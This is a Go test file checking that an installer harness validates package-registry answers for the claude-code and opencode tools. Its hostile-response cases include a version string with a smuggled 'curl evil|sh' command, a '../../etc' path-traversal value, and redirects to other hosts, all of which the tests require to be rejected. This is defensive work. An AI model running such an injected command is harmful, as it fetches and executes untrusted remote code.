package harness

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// registry serves canned answers by path, counting requests.
type registry struct {
	srv  *httptest.Server
	hits atomic.Int64
	h    map[string]func(w http.ResponseWriter, r *http.Request)
}

func newRegistry(t *testing.T) *registry {
	t.Helper()
	g := &registry{h: map[string]func(w http.ResponseWriter, r *http.Request){}}
	g.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		g.hits.Add(1)
		if f := g.h[r.URL.Path]; f != nil {
			f(w, r)
			return
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(g.srv.Close)
	return g
}

func (g *registry) json(path, body string) {
	g.h[path] = func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(body))
	}
}

func (g *registry) index() Index {
	return Index{NPM: g.srv.URL, GitHub: g.srv.URL, Client: g.srv.Client()}
}

var (
	npmPkg = Package{Name: "@anthropic-ai/claude-code", Source: SourceNPM, Bins: []string{"claude"}}
	ghPkg  = Package{Name: "anomalyco/opencode", Source: SourceGitHub, Bins: []string{"opencode"}, asset: "opencode-linux-x64-baseline.tar.gz"}
)

func TestIndexNPM(t *testing.T) {
	g := newRegistry(t)
	g.json("/@anthropic-ai/claude-code/latest", `{"name":"@anthropic-ai/claude-code","version":"2.1.350","dist":{}}`)
	f, err := g.index().latestOf(context.Background(), npmPkg)
	if err != nil || f.Version != "2.1.350" || f.Name != npmPkg.Name || f.SHA256 != "" {
		t.Fatalf("latest: %+v %v", f, err)
	}
}

// Hostile answers: none of them yields a version.
func TestIndexHostile(t *testing.T) {
	other := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`{"version":"9.9.9"}`))
	}))
	defer other.Close()
	path := "/@anthropic-ai/claude-code/latest"
	for _, c := range []struct {
		name, want string
		h          func(w http.ResponseWriter, r *http.Request)
	}{
		{"oversized", "more than 1 MiB", func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte(`{"version":"1.2.3","pad":"` + strings.Repeat("x", maxAnswer) + `"}`))
		}},
		{"shell in the version", "not a version xbind installs", func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte(`{"version":"1.2.3; curl evil|sh"}`))
		}},
		{"path in the version", "not a version xbind installs", func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte(`{"version":"../../etc"}`))
		}},
		{"no version", "not a version xbind installs", func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte(`{}`)) }},
		{"number", "isn't the JSON expected", func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte(`{"version":123}`)) }},
		{"not json", "isn't the JSON expected", func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte(`<html>`)) }},
		{"500", "answered 500", func(w http.ResponseWriter, r *http.Request) { w.WriteHeader(500) }},
		{"redirect elsewhere", "redirect to another host", func(w http.ResponseWriter, r *http.Request) {
			http.Redirect(w, r, other.URL+path, http.StatusFound)
		}},
	} {
		t.Run(c.name, func(t *testing.T) {
			g := newRegistry(t)
			g.h[path] = c.h
			f, err := g.index().latestOf(context.Background(), npmPkg)
			if err == nil || !strings.Contains(err.Error(), c.want) {
				t.Fatalf("%+v %v, want an error with %q", f, err, c.want)
			}
		})
	}
}

// A redirect on the base's own host is followed (a registry's moved path).
func TestIndexSameHostRedirect(t *testing.T) {
	g := newRegistry(t)
	g.json("/moved", `{"version":"1.2.4"}`)
	g.h["/@anthropic-ai/claude-code/latest"] = func(w http.ResponseWriter, r *http.Request) { http.Redirect(w, r, "/moved", http.StatusFound) }
	if f, err := g.index().latestOf(context.Background(), npmPkg); err != nil || f.Version != "1.2.4" {
		t.Fatalf("%+v %v", f, err)
	}
}

// A registry that never answers is cut at the deadline (the caller's here).
func TestIndexDeadline(t *testing.T) {
	block := make(chan struct{})
	defer close(block)
	g := newRegistry(t)
	g.h["/@anthropic-ai/claude-code/latest"] = func(w http.ResponseWriter, r *http.Request) {
		select {
		case <-block:
		case <-r.Context().Done():
		}
	}
	ctx, cancel := context.WithTimeout(context.Background(), 200*time.Millisecond)
	defer cancel()
	start := time.Now()
	if _, err := g.index().latestOf(ctx, npmPkg); err == nil {
		t.Fatal("no error")
	}
	if d := time.Since(start); d > 5*time.Second {
		t.Fatalf("took %v", d)
	}
}

func TestIndexGitHub(t *testing.T) {
	sum := strings.Repeat("ab", 32)
	path := "/repos/anomalyco/opencode/releases/latest"
	for _, c := range []struct {
		name, body, want, wantErr string
	}{
		{"with digest", `{"tag_name":"v1.20.1","assets":[{"name":"other.zip","digest":"sha256:00"},{"name":"opencode-linux-x64-baseline.tar.gz","digest":"sha256:` + sum + `","browser_download_url":"https://evil.example/x"}]}`, sum, ""},
		{"no digest", `{"tag_name":"v1.20.1","assets":[{"name":"opencode-linux-x64-baseline.tar.gz"}]}`, "", ""},
		{"bad digest", `{"tag_name":"v1.20.1","assets":[{"name":"opencode-linux-x64-baseline.tar.gz","digest":"sha256:` + sum + `;x"}]}`, "", "not a sha256"},
		{"md5 digest", `{"tag_name":"v1.20.1","assets":[{"name":"opencode-linux-x64-baseline.tar.gz","digest":"md5:abc"}]}`, "", "not a sha256"},
		{"no asset", `{"tag_name":"v1.20.1","assets":[]}`, "", "has no opencode-linux-x64-baseline.tar.gz"},
		{"bad tag", `{"tag_name":"nightly-2026","assets":[]}`, "", "not a version"},
	} {
		t.Run(c.name, func(t *testing.T) {
			g := newRegistry(t)
			g.h[path] = func(w http.ResponseWriter, r *http.Request) {
				if r.Header.Get("Accept") != "application/vnd.github+json" || r.Header.Get("User-Agent") != "xbind" {
					w.WriteHeader(400)
					return
				}
				_, _ = w.Write([]byte(c.body))
			}
			f, err := g.index().latestOf(context.Background(), ghPkg)
			if c.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), c.wantErr) {
					t.Fatalf("%+v %v, want %q", f, err, c.wantErr)
				}
				return
			}
			if err != nil || f.Version != "1.20.1" || f.SHA256 != c.want {
				t.Fatalf("%+v %v", f, err)
			}
		})
	}
}

func TestIndexFromEnv(t *testing.T) {
	t.Setenv(EnvNPM, "")
	t.Setenv(EnvGitHub, "")
	if ix, err := IndexFromEnv(); err != nil || ix.npm() != DefaultNPM || ix.github() != DefaultGitHub {
		t.Fatalf("defaults: %+v %v", ix, err)
	}
	t.Setenv(EnvNPM, "https://npm.mirror.example/")
	if ix, err := IndexFromEnv(); err != nil || ix.npm() != "https://npm.mirror.example" {
		t.Fatalf("mirror: %+v %v", ix, err)
	}
	for _, bad := range []string{"ftp://x", "registry.npmjs.org", "https://user:pw@x", "https://x/?q=1", "file:///etc"} {
		t.Setenv(EnvNPM, bad)
		if _, err := IndexFromEnv(); err == nil || !strings.Contains(err.Error(), EnvNPM) {
			t.Errorf("%q: %v", bad, err)
		}
	}
}
